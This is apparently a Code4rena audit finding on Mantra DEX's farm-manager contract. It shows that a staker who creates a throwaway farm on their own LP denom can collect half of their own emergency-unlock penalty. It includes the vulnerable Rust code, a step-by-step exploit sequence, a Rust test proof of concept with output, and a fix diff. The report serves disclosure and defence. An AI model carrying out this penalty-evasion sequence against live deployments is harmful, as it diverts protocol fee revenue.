# `withdraw_position()` pays the farm-owner penalty share to the withdrawing user, halving their emergency penalty

Risk: Medium   Links to affected code:
- https://github.com/code-423n4/2024-11-mantra-dex/blob/26714ea59dab7ecfafca9db1138d60adcf513588/contracts/farm-manager/src/position/commands.rs#L334-L387
- https://github.com/code-423n4/2024-11-mantra-dex/blob/26714ea59dab7ecfafca9db1138d60adcf513588/contracts/farm-manager/src/position/helpers.rs#L26
- https://github.com/code-423n4/2024-11-mantra-dex/blob/26714ea59dab7ecfafca9db1138d60adcf513588/contracts/farm-manager/src/manager/commands.rs#L181-L188

## Finding description and impact

On an emergency unlock, `withdraw_position()` splits the penalty: `PENALTY_FEE_SHARE` (50%, `helpers.rs:26`) goes to the unique owners of farms on the position's LP denom, the rest to the fee collector. The owner list is never filtered, so the withdrawing user is paid a share of their own penalty if they own a farm on that LP:

```rust
        let farms = get_farms_by_lp_denom(
            deps.storage,
            &position.lp_asset.denom,
            None,
            Some(MAX_ITEMS_LIMIT),
        )?;

        // get unique farm owners for this lp denom
        let unique_farm_owners: Vec<Addr> = farms
            .iter()
            .map(|farm| farm.owner.clone())          // <- includes info.sender
            .collect::<HashSet<_>>()
```

Creating a farm is open to anyone who pays the creation fee, and the owner can close it at once and get the unclaimed farm asset back (`manager/commands.rs:185-188`, `close_farms` at lines 209-219). So a staker who wants to leave early creates a minimum farm on their own LP, emergency-unlocks, and closes the farm.

**Impact.** In the test, with the suite's 10% penalty, Bob and Alice each stake 100,000,000 LP. Bob unlocks normally and pays 10,000,000 (asserted `stake / 10`). Alice first creates a farm of 1,000 uusdy (fee 1,000 uom), unlocks, and closes the farm: she pays 5,000,000 (asserted `stake / 20`), and her uusdy balance is back to its starting 1,000,000,000 (asserted). With no other farm, the fee collector would have received Bob's whole penalty (`commands.rs:361-363`); from Alice it receives 10,000,000 − 5,000,000 = 5,000,000 (`commands.rs:339-340`). The protocol loses half of every penalty this way, minus the farm creation fee the staker pays; it pays off whenever half the penalty is worth more than that fee. When genuine farms already exist on the LP, the staker's extra farm adds one more owner to the split and takes a share of what those owners would have received.

Severity: the penalty is protocol value that leaks to the user who should pay it, using only permissionless actions and the farm owner's close right that the README grants ("This role can at any point close the farm"). That fits Code4rena's Medium (value leak with stated assumptions; no direct theft of user funds). The README lists "Emergency penalty fee calculation and distribution among farm owners" as a focus area.

## Proof of Concept

Put `hunt_a_farm.rs` in `contracts/farm-manager/tests/` (it uses the existing `tests/common` suite).

```rust
    let stake = 100_000_000u128;
    open(&mut suite, &alice, "alice", &lp_a, stake);
    open(&mut suite, &bob, "bob", &lp_a, stake);
    suite.add_one_epoch();

    // Bob: plain emergency unlock, pays 10%
    suite.manage_position(&bob, PositionAction::Withdraw {
        identifier: "u-bob".to_string(), emergency_unlock: Some(true) }, vec![], |r| { r.unwrap(); });

    // Alice: minimum farm on her own LP, emergency unlock, close the farm
    suite.manage_farm(&alice, FarmAction::Fill { params: FarmParams {
            lp_denom: lp_a.clone(), start_epoch: None, preliminary_end_epoch: None, curve: None,
            farm_asset: Coin { denom: "uusdy".to_string(), amount: Uint128::new(1_000u128) },
            farm_identifier: Some("mine".to_string()) } },
        vec![coin(1_000, "uusdy"), coin(1_000, "uom")], |r| { r.unwrap(); });
    suite.manage_position(&alice, PositionAction::Withdraw {
        identifier: "u-alice".to_string(), emergency_unlock: Some(true) }, vec![], |r| { r.unwrap(); });
    suite.manage_farm(&alice, FarmAction::Close { farm_identifier: "m-mine".to_string() },
        vec![], |r| { r.unwrap(); });

    let start = 1_000_000_000u128;
    let bob_pen = start - *bob_lp.borrow();
    let alice_pen = start - *alice_lp.borrow();
    assert_eq!(bob_pen, stake / 10);
    assert_eq!(alice_pen, stake / 20);
    suite.query_balance("uusdy".to_string(), &alice, |b| {
        assert_eq!(b, Uint128::new(1_000_000_000u128)); // farm asset fully refunded
    });
```

Run (workspace root): `cargo test  hunt_ -- --test-threads=1` (only this test: `cargo test -p farm-manager --test hunt_a_farm hunt_a12`)

Output (our replay):
```
test hunt_a12_emergency_penalty_evaded_by_owning_a_farm ... ok
test result: ok. 9 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.17s
```

Arithmetic: 100,000,000 × 10% = 10,000,000 penalty; 50% of it (5,000,000) goes to the single farm owner, Alice, so her net penalty is 5,000,000.

## Recommended mitigation steps

Leave the withdrawing user out of the owners who share the penalty (untested):

```diff
         let unique_farm_owners: Vec<Addr> = farms
             .iter()
             .map(|farm| farm.owner.clone())
+            .filter(|owner| owner != &info.sender)
             .collect::<HashSet<_>>()
```
